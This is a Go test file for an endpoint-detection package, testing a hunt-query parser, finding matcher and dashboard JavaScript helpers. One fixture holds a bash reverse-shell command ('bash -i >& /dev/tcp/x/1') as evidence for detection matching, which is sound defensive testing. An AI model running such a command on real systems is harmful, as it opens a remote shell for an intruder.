package edr

import (
	"os/exec"
	"reflect"
	"regexp"
	"strings"
	"testing"
)

func TestParseHuntQueryForms(t *testing.T) {
	for q, want := range map[string]map[string]string{
		"host:web rule:ransom":        {"host": "web", "rule": "ransom"},
		"host: web rule: ransom":      {"host": "web", "rule": "ransom"},
		"rule: host:web":              {"host": "web"},
		"severity:":                   {},
		`cmdline: "/dev/tcp" exe:sh`:  {"cmdline": "/dev/tcp", "exe": "sh"},
		"cmdline: http://example.com": {"cmdline": "http://example.com"},
	} {
		if got := parseHuntQuery(q); !reflect.DeepEqual(got, want) {
			t.Errorf("parseHuntQuery(%q) = %v, want %v", q, got, want)
		}
	}
	f := Finding{Evidence: Event{Command: "bash -i >& /dev/tcp/x/1"}}
	if !matchHunt(f, parseHuntQuery("cmdline:/dev/tcp")) || matchHunt(f, parseHuntQuery("cmdline:netcat")) {
		t.Error("cmdline: must filter findings")
	}
}

// Runs the console's own sort and time helpers.
func TestDashboardSortAndTimeHelpers(t *testing.T) {
	node, err := exec.LookPath("node")
	if err != nil {
		t.Skip("node not installed")
	}
	src := dashSrc(t)
	var js strings.Builder
	for _, name := range []string{"fmtTime", "tblCmp", "tblCellText"} {
		body := regexp.MustCompile(`(?s)\n  function ` + name + `\(.*?\n  }\n`).FindString(src)
		if body == "" {
			t.Fatalf("function %s not found", name)
		}
		js.WriteString(body)
	}
	js.WriteString(`
const span = (t) => ({ textContent: t });
const stacked = { querySelector: () => ({ children: [span('70'), span('critical')] }) };
console.log([
  ['low', 'critical', 'info', 'medium', 'high'].sort(tblCmp).join(),
  fmtTime('0001-01-01T00:00:00Z'),
  fmtTime('2026-01-02T03:04:05Z'),
  tblCellText(stacked),
].join('|'));`)
	out, err := exec.Command(node, "-e", js.String()).CombinedOutput()
	if err != nil {
		t.Fatalf("node: %v\n%s", err, out)
	}
	if got, want := strings.TrimSpace(string(out)), "critical,high,medium,low,info|—|2026-01-02 03:04:05 UTC|70 critical"; got != want {
		t.Errorf("got %q, want %q", got, want)
	}
}
